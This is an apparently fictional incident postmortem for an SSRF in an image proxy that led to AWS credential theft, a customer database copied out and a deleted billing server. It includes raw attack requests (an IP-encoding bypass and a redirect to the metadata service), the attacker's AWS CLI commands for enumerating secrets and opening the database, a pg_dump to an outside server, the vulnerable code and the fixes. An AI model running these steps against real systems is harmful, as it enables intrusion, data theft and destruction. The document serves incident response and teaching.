---
title: SSRF to production outage
subtitle: How one image URL led to a stolen customer database and a deleted billing server in 106 minutes.
author: Incident response
date: 2025-03-18
version: "1.2"
classification: TLP:AMBER
tags: ["SEV-1", "AWS", "Fictional example"]
theme: ember
---

<!-- Fictional incident. IPs come from the RFC 5737 documentation ranges, account IDs and keys from AWS documentation. -->

# Summary {#summary icon=document}

On 11 March 2025 an attacker used a server-side request forgery (SSRF) flaw in the image proxy to steal the temporary credentials of its IAM role. With that role they read **{{cloudtrail | where:event=GetSecretValue | where:result=success | count}} secrets**, copied the customer database to an outside server and, through an overly broad trust policy, deleted the production billing server. The attacker is out, billing is restored, and the two permissions that made the spread possible are gone.

```block:stats
{
  "id": "headline",
  "items": [
    { "label": "Customer records copied", "value": "=impact#/records", "format": "number", "note": "names, emails, invoices", "status": "danger" },
    { "label": "Data sent out", "value": "=egress | where:phase=exfiltration | sum:egress_bytes", "format": "bytes", "note": "over 56 minutes", "status": "danger" },
    { "label": "Billing outage", "value": "=impact#/outage_seconds", "format": "seconds", "note": "restored from image" },
    { "label": "Breach to detection", "value": "1h 30m", "note": "found through the outage, not the theft", "status": "warning" }
  ]
}
```

:::tabs
== For executives
**What happened.** An outsider copied {{impact#/records | number}} customer records and took billing offline for just under three hours. No card numbers were exposed; those are held by the payment provider.

**What it means.** The regulator was notified within 72 hours and affected customers were contacted on 14 March. We expect no further loss: the stolen access stopped working at 04:12 UTC on the day itself.

**What we need.** Approval for the four remaining fixes in [Remediation](#remediation), about six engineering weeks. The largest is separating each application's database access, which would have limited this to the image service.

== For SecOps
- **Entry:** rotating VPN exit nodes, see [source addresses](#ioc-table). Blocking by address would not have held for long.
- **Missed signals:** the proxy logged [three failed fetches of internal addresses](#ssrf-sequence@2) in four minutes, and GuardDuty raised `InstanceCredentialExfiltration` at 02:19. That finding went to a mailbox nobody reads at night.
- **Detections to add:** role credentials used outside the VPC, security group ingress on database ports, and termination protection being switched off. The [CloudTrail table](#cloudtrail-table) has the exact events.

== For cloud engineering
- **Root cause:** the proxy checked the address of the *first* URL but followed redirects without checking again. [Vulnerable code](ref:code#proxy-before), [fix](ref:code#proxy-fix).
- **Why it spread:** instance metadata v1 was still enabled, the role could change security groups, and `deploy-maintenance` in production trusted the [entire application account](ref:policies#/trust_before).
- **Check your own services:** any instance with `HttpTokens: optional`, and any trust policy whose principal ends in `:root`.
:::

# Timeline {#timeline icon=schedule}

All times are UTC. Select an event for the evidence behind it, or play the whole sequence.

```block:timeline
{
  "id": "attack-timeline",
  "title": "From first probe to containment",
  "events": [
    { "id": "recon", "phase": "Initial access", "time": "2025-03-11T01:52:10Z", "title": "Scanning starts from rotating VPN addresses", "tag": "T1595", "description": "Path discovery against `img.meridian.example`. Each address sends fewer than 20 requests, which stays under the rate limit.", "payloads": ["logs#recon"] },
    { "id": "ssrf-fail", "time": "2025-03-11T02:03:41Z", "title": "Three SSRF attempts fail", "tag": "T1190", "status": "warning", "description": "The proxy rejects two forms of the metadata address, and a request to an internal port times out. Nothing alerts.", "payloads": ["logs#proxy"] },
    { "id": "ssrf-ok", "time": "2025-03-11T02:11:07Z", "title": "A redirect slips past the address check", "tag": "T1190", "status": "danger", "description": "The fourth attempt points at the attacker's own server, which redirects to the metadata service. See the [full exchange](#ssrf-sequence@7).", "payloads": ["http#try4-request"] },
    { "id": "creds", "time": "2025-03-11T02:11:31Z", "title": "Role credentials stolen", "tag": "T1552.005", "status": "danger", "payloads": ["http#creds-response"] },
    { "id": "identity", "phase": "Discovery and collection", "time": "2025-03-11T02:14:55Z", "title": "Credentials used from outside AWS", "tag": "T1078.004", "status": "danger", "description": "`GetCallerIdentity` from 198.51.100.77. GuardDuty raised a finding five minutes later.", "payloads": ["logs#guardduty"] },
    { "id": "secrets", "time": "2025-03-11T02:16:12Z", "title": "Secrets Manager enumerated", "tag": "T1555.006", "status": "danger", "description": "Four secrets read in 27 seconds, including the database administrator password.", "payloads": ["shell#secrets", "records#ct-06"] },
    { "id": "open-db", "time": "2025-03-11T02:29:07Z", "title": "Database opened to the internet", "tag": "T1562.007", "status": "danger", "description": "One ingress rule and one setting made the private database reachable.", "payloads": ["shell#open-db", "records#ct-12"] },
    { "id": "dump", "phase": "Exfiltration", "time": "2025-03-11T02:32:20Z", "title": "Database copied to an outside server", "tag": "T1048", "status": "danger", "description": "A plain `pg_dump` over a single connection. [Outbound traffic](#egress-chart) was 40 times the usual level.", "payloads": ["shell#dump", "logs#postgres"] },
    { "id": "cover", "time": "2025-03-11T03:29:50Z", "title": "Database closed again to hide the change", "tag": "T1070", "status": "warning" },
    { "id": "assume", "phase": "Impact", "time": "2025-03-11T03:34:02Z", "title": "Cross-account role assumed", "tag": "T1550.001", "status": "danger", "description": "The production role trusted every identity in the application account.", "payloads": ["policies#/trust_before", "records#ct-18"] },
    { "id": "terminate", "time": "2025-03-11T03:38:12Z", "title": "Production billing server terminated", "tag": "T1485", "status": "danger", "payloads": ["shell#terminate", "records#ct-22"] },
    { "id": "page", "phase": "Response", "time": "2025-03-11T03:41:30Z", "title": "On-call paged for a billing outage", "status": "info", "description": "The first alert anyone saw." },
    { "id": "revoke", "time": "2025-03-11T04:12:15Z", "title": "Role sessions revoked", "status": "success", "description": "A deny policy on sessions issued before 04:12 ended both stolen sessions. The attacker's next call, at 04:13:02, was denied.", "payloads": [{ "ref": "policies#/revoke_sessions", "title": "Deny policy" }] },
    { "id": "restored", "time": "2025-03-11T06:30:00Z", "title": "Billing restored", "status": "success", "description": "Rebuilt from the nightly image. The attempt to delete the snapshot had been denied." }
  ]
}
```

# Entry point {#entry icon=alert}

The image proxy fetches a picture from a URL the caller provides. It refused internal addresses, but only looked at the URL it was given, not at where that URL led.

```block:sequence
{
  "id": "ssrf-sequence",
  "title": "Three failed attempts, then a redirect that works",
  "description": "Select any message to see the raw request or response.",
  "actors": [
    { "id": "attacker", "label": "Attacker", "sublabel": "VPN exit node", "kind": "attacker", "status": "danger" },
    { "id": "proxy", "label": "Image proxy", "sublabel": "EC2, app account", "kind": "server" },
    { "id": "redirector", "label": "Redirect host", "sublabel": "attacker-run", "kind": "external", "status": "danger" },
    { "id": "imds", "label": "Metadata service", "sublabel": "169.254.169.254", "kind": "secret" }
  ],
  "items": [
    { "type": "divider", "label": "Blocked attempts" },
    { "type": "message", "id": "try1", "from": "attacker", "to": "proxy", "label": "url=http://169.254.169.254/…", "time": "02:03:41", "description": "The obvious form. The deny list contains this exact address.", "payloads": ["http#try1-request"] },
    { "type": "message", "id": "try1-r", "from": "proxy", "to": "attacker", "label": "403 address not allowed", "style": "return", "status": "success", "time": "02:03:41", "description": "Blocked. The error message confirms to the attacker that there is an address filter to work around.", "payloads": [{ "ref": "http#try1-response", "lines": "5" }] },
    { "type": "message", "id": "try2", "from": "attacker", "to": "proxy", "label": "url=http://2852039166/…", "time": "02:05:02", "description": "The same address written as one decimal number. The filter resolves the host before comparing, so this fails too.", "payloads": ["http#try2-request"] },
    { "type": "message", "id": "try2-r", "from": "proxy", "to": "attacker", "label": "403 address not allowed", "style": "return", "status": "success", "time": "02:05:02", "payloads": ["http#try1-response"] },
    { "type": "message", "id": "try3", "from": "attacker", "to": "proxy", "label": "url=http://10.0.12.9:8080/admin", "time": "02:07:18", "description": "A guess at an internal service. Private ranges were missing from the deny list, but nothing listens there.", "payloads": ["http#try3-request"] },
    { "type": "message", "id": "try3-r", "from": "proxy", "to": "attacker", "label": "504 after 10 s", "style": "return", "status": "warning", "time": "02:07:28", "description": "The slow failure proves that the proxy tried to connect. Requests *do* leave from inside the network.", "payloads": ["http#try3-response"] },
    { "type": "divider", "label": "Successful exploit" },
    { "type": "message", "id": "try4", "from": "attacker", "to": "proxy", "label": "url=https://cdn.attacker.example/a.png", "status": "danger", "time": "02:11:07", "description": "A harmless public address, which passes the filter.", "payloads": ["http#try4-request"] },
    { "type": "message", "id": "fetch", "from": "proxy", "to": "redirector", "label": "GET /a.png", "status": "danger", "payloads": ["http#redirect-request", { "ref": "code#proxy-before", "title": "Why it follows", "lines": "9-12" }] },
    { "type": "message", "id": "redirect", "from": "redirector", "to": "proxy", "label": "302 to the metadata address", "style": "return", "status": "danger", "description": "The HTTP client follows the redirect by itself. **The filter never sees the second address.**", "payloads": [{ "ref": "http#redirect-response", "lines": "2" }] },
    { "type": "message", "id": "imds-get", "from": "proxy", "to": "imds", "label": "GET …/iam/security-credentials/image-proxy-role", "status": "danger", "time": "02:11:31", "description": "Metadata v1 answers any plain GET. Version 2 would have required a token from a PUT request, which this flaw cannot send.", "payloads": ["http#imds-request"] },
    { "type": "message", "id": "imds-ok", "from": "imds", "to": "proxy", "label": "200 temporary credentials", "style": "return", "status": "danger", "payloads": [{ "ref": "http#creds-response", "lines": "7-9" }] },
    { "type": "message", "id": "leak", "from": "proxy", "to": "attacker", "label": "200 body passed through", "style": "return", "status": "danger", "time": "02:11:31", "description": "The proxy does not check that the response is an image, so the credentials reach the attacker unchanged. They are valid for six hours.", "payloads": [{ "ref": "http#creds-response", "lines": "7-10" }, { "ref": "code#proxy-before", "title": "Missing check", "lines": "13" }] },
    { "type": "state", "actor": "attacker", "label": "Holds image-proxy-role", "status": "danger" }
  ]
}
```

> [!IMPORTANT] Root cause
> The address check and the fetch disagreed about the destination. The [fix](ref:code#proxy-fix) resolves and checks the address again on every redirect, connects to exactly that address, and rejects anything that is not an image.

# Spread and theft {#spread icon=network}

```block:graph
{
  "id": "blast-graph",
  "title": "One stolen role reached two accounts",
  "groups": [
    { "id": "app", "label": "Application account 111122223333", "kind": "cloud" },
    { "id": "vpc", "label": "VPC", "kind": "network", "parent": "app" },
    { "id": "prod", "label": "Production account 444455556666", "kind": "cloud" }
  ],
  "nodes": [
    { "id": "vpn", "label": "Attacker", "sublabel": "13 VPN addresses", "kind": "attacker", "status": "danger", "description": "Traffic came from two commercial VPN ranges. See the [address list](#ioc-table)." },
    { "id": "drop", "label": "Outside server", "sublabel": "198.51.100.77", "kind": "server", "status": "danger", "description": "Received the database dump and made the first API calls." },
    { "id": "proxy", "label": "Image proxy", "sublabel": "metadata v1 enabled", "kind": "server", "group": "vpc", "payloads": [{ "ref": "code#proxy-before", "title": "Fetch handler" }] },
    { "id": "db", "label": "customer-db", "sublabel": "RDS PostgreSQL", "kind": "database", "group": "vpc", "description": "{{impact#/records | number}} customer records." },
    { "id": "role", "label": "image-proxy-role", "sublabel": "IAM role", "kind": "identity", "group": "app", "description": "Meant to read one signing key. In practice it could read every secret under `app/` and change security groups.", "payloads": [{ "ref": "policies#/role_before", "title": "Policy at the time" }, { "ref": "policies#/role_after", "title": "Policy now" }] },
    { "id": "secrets", "label": "Secrets Manager", "sublabel": "4 secrets read", "kind": "secret", "group": "app" },
    { "id": "maint", "label": "deploy-maintenance", "sublabel": "IAM role", "kind": "identity", "group": "prod", "payloads": [{ "ref": "policies#/trust_before", "title": "Trust before" }, { "ref": "policies#/trust_after", "title": "Trust now" }] },
    { "id": "billing", "label": "Billing server", "sublabel": "i-0b1llingexample", "kind": "compute", "group": "prod" }
  ],
  "edges": [
    { "id": "e-ssrf", "from": "vpn", "to": "proxy", "label": "SSRF" },
    { "id": "e-creds", "from": "proxy", "to": "role", "label": "steals credentials" },
    { "id": "e-secrets", "from": "role", "to": "secrets", "label": "reads secrets" },
    { "id": "e-open", "from": "role", "to": "db", "label": "opens port 5432" },
    { "id": "e-dump", "from": "db", "to": "drop", "label": "pg_dump" },
    { "id": "e-assume", "from": "role", "to": "maint", "label": "assumes role" },
    { "id": "e-kill", "from": "maint", "to": "billing", "label": "terminates" }
  ],
  "steps": [
    { "title": "The flaw hands over the role", "focus": ["e-ssrf", "e-creds"], "set": { "proxy": { "status": "danger" }, "role": { "status": "danger", "badge": "stolen" } }, "description": "From here on the attacker no longer needs the proxy. Every following call goes straight to the AWS API.", "payloads": [{ "ref": "http#creds-response", "lines": "7-9" }] },
    { "title": "Secrets Manager gives up the database password", "focus": ["e-secrets"], "set": { "secrets": { "status": "danger" } }, "description": "`ListSecrets`, then one read per secret. A fifth, `platform/root-ca`, was denied because it sits outside the `app/` path.", "payloads": ["shell#secrets", "records#ct-06"] },
    { "title": "The role opens the database to the outside", "focus": ["e-open"], "set": { "db": { "status": "warning", "badge": "public" } }, "description": "Nobody uses this permission in normal operation. It was copied from a template in 2022.", "payloads": ["shell#open-db", { "ref": "policies#/role_before", "title": "Role policy", "lines": "18-26" }] },
    { "title": "The customer database leaves the network", "focus": ["e-dump"], "set": { "db": { "status": "danger" } }, "description": "**{{egress | where:phase=exfiltration | sum:egress_bytes | bytes}}** to a single address.", "payloads": ["shell#dump", "logs#postgres"] },
    { "title": "A broad trust policy opens production", "focus": ["e-assume"], "set": { "maint": { "status": "danger", "badge": "assumed" } }, "description": "`deploy-maintenance` trusted the account root, which means *any* identity in the application account that may call `AssumeRole`.", "payloads": [{ "ref": "policies#/trust_before", "title": "Trust policy", "lines": "7" }, "records#ct-18"] },
    { "title": "The billing server is deleted", "focus": ["e-kill"], "set": { "billing": { "status": "danger", "sublabel": "terminated 03:38:12" } }, "description": "Termination protection was on. The same role was allowed to switch it off.", "payloads": ["shell#terminate", "records#ct-22"] }
  ]
}
```

```block:chart
{
  "id": "egress-chart",
  "title": "Outbound database traffic was 40 times normal for an hour",
  "description": "Bytes sent by `customer-db` per ten minutes, 11 March, UTC.",
  "type": "combo",
  "data": "egress",
  "x": "time",
  "xLabel": "Start of interval",
  "series": [
    { "id": "egress", "field": "egress_bytes", "type": "bar", "label": "Sent", "color": 8 },
    { "id": "baseline", "field": "baseline_bytes", "type": "line", "label": "Same night, previous week", "color": 1, "dashed": true }
  ],
  "axes": { "left": { "label": "Bytes per 10 min", "format": "bytes" } },
  "annotations": [
    { "y": 2000000000, "label": "Proposed alert at 2 GB" }
  ]
}
```

## The whole attack in six steps

This walkthrough follows the attacker across the diagrams above and ties each move to its CloudTrail record.

```block:playthrough
{
  "id": "full-attack",
  "stage": ["blast-graph", "egress-chart", "cloudtrail-table"],
  "labels": { "blast-graph": "Infrastructure", "egress-chart": "Database traffic", "cloudtrail-table": "CloudTrail" },
  "steps": [
    { "title": "Credentials leave the instance", "description": "The first call from outside AWS. This is the earliest point at which the theft was visible in logs.", "focus": { "blast-graph": ["e-creds"], "cloudtrail-table": ["ct-01"] }, "set": { "blast-graph": { "role": { "status": "danger", "badge": "stolen" } } }, "payloads": ["records#ct-01", "logs#guardduty"] },
    { "title": "Secrets read in under half a minute", "focus": { "cloudtrail-table": ["ct-04", "ct-05", "ct-06", "ct-07", "ct-08", "ct-09"], "blast-graph": ["e-secrets"] }, "payloads": ["records#ct-06"] },
    { "title": "Database exposed", "description": "The stolen role could also change the network. One rule admitted the attacker's server on port 5432, and one setting gave the database a public address.", "focus": { "blast-graph": ["e-open"], "cloudtrail-table": ["ct-12", "ct-13"] }, "set": { "blast-graph": { "db": { "status": "danger", "badge": "public" } } }, "payloads": ["records#ct-12"] },
    { "title": "An hour of outbound traffic", "description": "One connection held at line rate. An alert at 2 GB per ten minutes would have fired by 02:50, **almost forty minutes before the copy finished**.", "focus": { "egress-chart": ["egress@02:30", "egress@02:40", "egress@02:50", "egress@03:00", "egress@03:10", "egress@03:20", "y:Proposed alert at 2 GB"], "blast-graph": ["e-dump"] }, "payloads": ["logs#postgres"] },
    { "title": "Into production", "description": "The first guess, `OrganizationAccountAccessRole`, was denied. The second worked.", "focus": { "cloudtrail-table": ["ct-17", "ct-18"], "blast-graph": ["e-assume"] }, "set": { "blast-graph": { "maint": { "status": "danger" } } }, "payloads": ["records#ct-18"] },
    { "title": "Destruction, partly prevented", "description": "The server was lost. Attempts to stop the audit trail and delete the backup snapshot were denied, which is why recovery took hours and not days.", "focus": { "cloudtrail-table": ["ct-20", "ct-21", "ct-22", "ct-23"], "blast-graph": ["e-kill"] }, "set": { "blast-graph": { "billing": { "status": "danger", "badge": "deleted" } } }, "payloads": ["records#ct-22"] }
  ]
}
```

# Evidence {#evidence icon=log}

## API calls

```block:table
{
  "id": "cloudtrail-table",
  "title": "CloudTrail events from the stolen sessions",
  "description": "Search terms combine: `denied iam` finds denied IAM calls. Rows with a raw record expand.",
  "data": "cloudtrail",
  "columns": [
    { "field": "time", "label": "Time (UTC)", "format": "time" },
    { "field": "event", "type": "code" },
    { "field": "service" },
    { "field": "severity", "type": "badge", "statuses": { "critical": "danger", "high": "warning", "medium": "info", "low": "neutral" } },
    { "field": "result", "type": "badge", "statuses": { "success": "warning", "denied": "neutral" } },
    { "field": "source_ip", "label": "Source", "type": "code" },
    { "field": "target", "type": "code", "wrap": true },
    { "field": "principal", "type": "code", "hidden": true },
    { "field": "account", "type": "code", "format": "text", "align": "left", "hidden": true }
  ],
  "detail": [{ "field": "record", "isRef": true, "title": "Raw event" }]
}
```

## Indicators

```block:table
{
  "id": "ioc-table",
  "title": "Indicators of compromise",
  "data": "iocs",
  "columns": [
    { "field": "type", "type": "badge" },
    { "field": "value", "type": "code" },
    { "field": "first_seen", "label": "First seen (UTC)", "format": "time" },
    { "field": "requests", "type": "bar" },
    { "field": "action", "type": "badge", "statuses": { "Blocked": "success", "Revoked": "success", "Monitoring": "warning" } },
    { "field": "note", "wrap": true }
  ],
  "sort": { "field": "first_seen" }
}
```

## Raw payloads

```block:payload
{
  "id": "raw-payloads",
  "title": "Code and configuration at the time of the incident",
  "items": [
    { "ref": "code#proxy-before", "lines": "7,9-13" },
    "code#proxy-fix",
    { "ref": "code#imds-fix" },
    { "ref": "policies#/role_before", "title": "Role policy before" }
  ]
}
```

# Remediation {#remediation icon=shield}

The first three fixes were completed during the response. The rest need planning time.

| Fix | Stops | Owner | Status | Due |
|---|---|---|---|---|
| Check every redirect target | Initial access | Media team | Done | 2025-03-11 |
| Require metadata v2 on all instances | Credential theft | Platform | Done | 2025-03-12 |
| Limit `deploy-maintenance` to the deploy pipeline | Production access | Platform | Done | 2025-03-12 |
| Reduce `image-proxy-role` to one secret | Secret theft | Media team | In review | 2025-03-21 |
| Route GuardDuty findings to the on-call pager | Slow detection | SecOps | In progress | 2025-03-25 |
| Alert on database traffic above 2 GB per 10 minutes | Silent copying | SecOps | In progress | 2025-03-28 |
| Separate database credentials per application | Blast radius | Data platform | Planned | 2025-05-02 |

:::columns
== What worked
- The organisation-wide audit trail could not be stopped from a member account.
- Snapshot deletion was denied by an explicit policy.
- Responders revoked sessions instead of deleting the role, which kept the proxy running.

== What did not
- Three failed attempts in four minutes raised no alert.
- The one finding that described the theft went to an unread mailbox.
- Trust between accounts had no owner and had not been reviewed since 2022.
:::

```dataset id=impact
{ "records": 1284310, "outage_seconds": 10308 }
```

```dataset id=cloudtrail src=data/cloudtrail.csv
```

```dataset id=egress key=time src=data/egress.csv
```

```dataset id=iocs key=value format=csv
type,value,first_seen,requests,action,note
IP,203.0.113.42,2025-03-11T02:24:41Z,212,Blocked,"VPN exit node, database changes"
IP,203.0.113.118,2025-03-11T03:32:44Z,87,Blocked,"VPN exit node, production access"
IP,198.51.100.77,2025-03-11T02:14:55Z,341,Blocked,"Rented server, received the dump"
IP,203.0.113.7,2025-03-11T01:52:10Z,19,Monitoring,Scanning
IP,203.0.113.19,2025-03-11T01:53:02Z,18,Monitoring,Scanning
IP,203.0.113.23,2025-03-11T01:53:58Z,19,Monitoring,Scanning
IP,203.0.113.61,2025-03-11T01:55:12Z,17,Monitoring,Scanning
IP,203.0.113.88,2025-03-11T01:56:40Z,19,Monitoring,Scanning
IP,198.51.100.14,2025-03-11T01:58:03Z,16,Monitoring,Scanning
IP,198.51.100.31,2025-03-11T01:59:21Z,18,Monitoring,Scanning
IP,198.51.100.52,2025-03-11T02:03:41Z,2,Blocked,"SSRF attempts 1 and 2"
IP,198.51.100.90,2025-03-11T02:07:18Z,1,Blocked,SSRF attempt 3
IP,203.0.113.201,2025-03-11T02:11:07Z,2,Blocked,Successful SSRF
IP,203.0.113.230,2025-03-11T02:00:44Z,15,Monitoring,Scanning
Domain,cdn.attacker.example,2025-03-11T02:11:07Z,2,Blocked,Redirects to the metadata address
Access key,ASIAIOSFODNN7EXAMPLE,2025-03-11T02:14:55Z,,Revoked,Stolen role session
Access key,ASIAI44QH8DHBEXAMPLE,2025-03-11T03:34:02Z,,Revoked,Session in the production account
User agent,curl/8.5.0,2025-03-11T01:52:10Z,,Monitoring,"Used throughout, too common to block"
```

```dataset id=http format=snippets
=== try1-request http Request 1
GET /fetch?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: img.meridian.example
User-Agent: curl/8.5.0
Accept: */*
X-Forwarded-For: 198.51.100.52

=== try1-response http Response
HTTP/1.1 403 Forbidden
Content-Type: application/json
X-Request-Id: 5f1c-02a7

{"error": "address not allowed", "host": "169.254.169.254"}

=== try2-request http Request 2
GET /fetch?url=http://2852039166/latest/meta-data/ HTTP/1.1
Host: img.meridian.example
User-Agent: curl/8.5.0
Accept: */*
X-Forwarded-For: 198.51.100.52

=== try3-request http Request 3
GET /fetch?url=http://10.0.12.9:8080/admin HTTP/1.1
Host: img.meridian.example
User-Agent: curl/8.5.0
Accept: */*
X-Forwarded-For: 198.51.100.90

=== try3-response http Response
HTTP/1.1 504 Gateway Timeout
Content-Type: application/json
X-Upstream-Duration: 10.002

{"error": "upstream timeout", "upstream": "10.0.12.9:8080"}

=== try4-request http Request 4
GET /fetch?url=https://cdn.attacker.example/a.png HTTP/1.1
Host: img.meridian.example
User-Agent: curl/8.5.0
Accept: */*
X-Forwarded-For: 203.0.113.201

=== redirect-request http Proxy request
GET /a.png HTTP/1.1
Host: cdn.attacker.example
User-Agent: meridian-image-proxy/3.2

=== redirect-response http Redirect
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/image-proxy-role
Content-Type: text/html

<html><body>Moved <a href="/a.png">here</a></body></html>

=== imds-request http Metadata request
GET /latest/meta-data/iam/security-credentials/image-proxy-role HTTP/1.1
Host: 169.254.169.254
User-Agent: meridian-image-proxy/3.2

=== creds-response http Stolen credentials
HTTP/1.1 200 OK
Content-Type: application/json

{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAIOSFODNN7EXAMPLE",
  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "Token": "IQoJb3JpZ2luX2VjEXAMPLETOKEN",
  "Expiration": "2025-03-11T08:11:02Z"
}
```

```dataset id=shell format=snippets
=== secrets bash Commands
# Reconstructed from CloudTrail; the order and arguments match the records.
aws secretsmanager list-secrets --query 'SecretList[].Name'
for name in app/image-proxy/signing-key app/customer-db/admin app/mailer/smtp \
            platform/root-ca app/payments/webhook; do
  aws secretsmanager get-secret-value --secret-id "$name" --output json
done

=== open-db bash Commands
aws ec2 authorize-security-group-ingress --group-id sg-0a11example \
  --protocol tcp --port 5432 --cidr 198.51.100.77/32
aws rds modify-db-instance --db-instance-identifier customer-db \
  --publicly-accessible --apply-immediately

=== dump bash Commands
pg_dump "host=customer-db.example.us-east-1.rds.amazonaws.com user=admin dbname=customers" \
  --format=custom --file=/srv/c.dump

=== terminate bash Commands
aws ec2 modify-instance-attribute --instance-id i-0b1llingexample --no-disable-api-termination
aws ec2 terminate-instances --instance-ids i-0b1llingexample
```

```dataset id=logs format=snippets
=== recon log Load balancer
2025-03-11T01:52:10Z 203.0.113.7 "GET /robots.txt" 404 curl/8.5.0
2025-03-11T01:52:11Z 203.0.113.7 "GET /fetch" 400 curl/8.5.0
2025-03-11T01:53:02Z 203.0.113.19 "GET /fetch?url=" 400 curl/8.5.0
2025-03-11T01:53:58Z 203.0.113.23 "GET /fetch?url=https://example.com/" 200 curl/8.5.0

=== proxy log Image proxy
2025-03-11T02:03:41Z WARN  fetch refused reason=denylist host=169.254.169.254 client=198.51.100.52
2025-03-11T02:05:02Z WARN  fetch refused reason=denylist host=2852039166 resolved=169.254.169.254 client=198.51.100.52
2025-03-11T02:07:28Z ERROR fetch failed reason=timeout host=10.0.12.9:8080 client=198.51.100.90
2025-03-11T02:11:31Z INFO  fetch ok bytes=1322 type=application/json client=203.0.113.201

=== guardduty json GuardDuty finding
{
  "type": "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS",
  "severity": 8,
  "createdAt": "2025-03-11T02:19:58Z",
  "resource": { "accessKeyDetails": { "userName": "image-proxy-role" } },
  "service": { "action": { "awsApiCallAction": { "api": "GetCallerIdentity" } } },
  "notification": "sent to security-findings@meridian.example"
}

=== postgres log PostgreSQL
2025-03-11 02:32:20 UTC LOG:  connection authorized: user=admin database=customers host=198.51.100.77
2025-03-11 02:32:21 UTC LOG:  statement: COPY public.customers TO stdout;
2025-03-11 02:58:07 UTC LOG:  statement: COPY public.invoices TO stdout;
2025-03-11 03:28:49 UTC LOG:  disconnection: session time: 0:56:29 user=admin host=198.51.100.77
```

```dataset id=code format=snippets
=== proxy-before python Vulnerable handler
BLOCKED = {"169.254.169.254", "127.0.0.1"}


@app.get("/fetch")
def fetch(url: str):
    host = urlparse(url).hostname
    if socket.gethostbyname(host) in BLOCKED:
        raise Forbidden("address not allowed")
    # requests follows redirects by default, without this check
    response = requests.get(
        url, timeout=10,
    )
    return Response(response.content, mimetype=response.headers["Content-Type"])

=== proxy-fix diff Fix
--- a/proxy/fetch.py
+++ b/proxy/fetch.py
@@ -1,13 +1,22 @@
-BLOCKED = {"169.254.169.254", "127.0.0.1"}
-
+def public_address(url):
+    address = ipaddress.ip_address(socket.gethostbyname(urlparse(url).hostname))
+    if not address.is_global:
+        raise Forbidden("address not allowed")
+    return address
 
 @app.get("/fetch")
 def fetch(url: str):
-    host = urlparse(url).hostname
-    if socket.gethostbyname(host) in BLOCKED:
-        raise Forbidden("address not allowed")
-    response = requests.get(
-        url, timeout=10,
-    )
+    for _ in range(MAX_REDIRECTS):
+        # Connect to the address that was checked, so DNS cannot change in between.
+        response = get_pinned(url, public_address(url), allow_redirects=False)
+        if not response.is_redirect:
+            break
+        url = urljoin(url, response.headers["Location"])
+    if not response.headers["Content-Type"].startswith("image/"):
+        raise Forbidden("not an image")
     return Response(response.content, mimetype=response.headers["Content-Type"])

=== imds-fix hcl Metadata v2
resource "aws_launch_template" "image_proxy" {
  name_prefix = "image-proxy-"

  metadata_options {
    http_endpoint               = "enabled"
    http_tokens                 = "required" # no more plain GET
    http_put_response_hop_limit = 1
  }
}
```

```dataset id=policies
{
  "role_before": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "AppSecrets",
        "Effect": "Allow",
        "Action": ["secretsmanager:ListSecrets", "secretsmanager:GetSecretValue"],
        "Resource": "arn:aws:secretsmanager:us-east-1:111122223333:secret:app/*"
      },
      {
        "Sid": "CopiedFromTemplate",
        "Effect": "Allow",
        "Action": ["ec2:Describe*", "ec2:AuthorizeSecurityGroupIngress", "ec2:RevokeSecurityGroupIngress", "rds:Describe*", "rds:ModifyDBInstance"],
        "Resource": "*"
      },
      { "Sid": "CrossAccount", "Effect": "Allow", "Action": "sts:AssumeRole", "Resource": "*" }
    ]
  },
  "role_after": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "SigningKeyOnly",
        "Effect": "Allow",
        "Action": "secretsmanager:GetSecretValue",
        "Resource": "arn:aws:secretsmanager:us-east-1:111122223333:secret:app/image-proxy/signing-key-*"
      }
    ]
  },
  "trust_before": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Effect": "Allow",
        "Principal": { "AWS": "arn:aws:iam::111122223333:root" },
        "Action": "sts:AssumeRole"
      }
    ]
  },
  "trust_after": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Effect": "Allow",
        "Principal": { "AWS": "arn:aws:iam::111122223333:role/deploy-pipeline" },
        "Action": "sts:AssumeRole",
        "Condition": { "StringEquals": { "sts:ExternalId": "deploy-2025" } }
      }
    ]
  },
  "revoke_sessions": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Effect": "Deny",
        "Action": "*",
        "Resource": "*",
        "Condition": { "DateLessThan": { "aws:TokenIssueTime": "2025-03-11T04:12:15Z" } }
      }
    ]
  }
}
```

```dataset id=records
[
  {
    "id": "ct-01",
    "eventTime": "2025-03-11T02:14:55Z",
    "eventSource": "sts.amazonaws.com",
    "eventName": "GetCallerIdentity",
    "sourceIPAddress": "198.51.100.77",
    "userAgent": "aws-cli/2.15.17",
    "userIdentity": { "type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/image-proxy-role/i-0pr0xyexample", "accessKeyId": "ASIAIOSFODNN7EXAMPLE" }
  },
  {
    "id": "ct-06",
    "eventTime": "2025-03-11T02:17:09Z",
    "eventSource": "secretsmanager.amazonaws.com",
    "eventName": "GetSecretValue",
    "sourceIPAddress": "198.51.100.77",
    "requestParameters": { "secretId": "app/customer-db/admin" },
    "userIdentity": { "type": "AssumedRole", "accessKeyId": "ASIAIOSFODNN7EXAMPLE" }
  },
  {
    "id": "ct-12",
    "eventTime": "2025-03-11T02:29:07Z",
    "eventSource": "ec2.amazonaws.com",
    "eventName": "AuthorizeSecurityGroupIngress",
    "sourceIPAddress": "203.0.113.42",
    "requestParameters": { "groupId": "sg-0a11example", "ipPermissions": [{ "ipProtocol": "tcp", "fromPort": 5432, "toPort": 5432, "ipRanges": ["198.51.100.77/32"] }] },
    "responseElements": { "_return": true }
  },
  {
    "id": "ct-18",
    "eventTime": "2025-03-11T03:34:02Z",
    "eventSource": "sts.amazonaws.com",
    "eventName": "AssumeRole",
    "sourceIPAddress": "203.0.113.118",
    "requestParameters": { "roleArn": "arn:aws:iam::444455556666:role/deploy-maintenance", "roleSessionName": "maint" },
    "responseElements": { "credentials": { "accessKeyId": "ASIAI44QH8DHBEXAMPLE", "expiration": "2025-03-11T04:34:02Z" } }
  },
  {
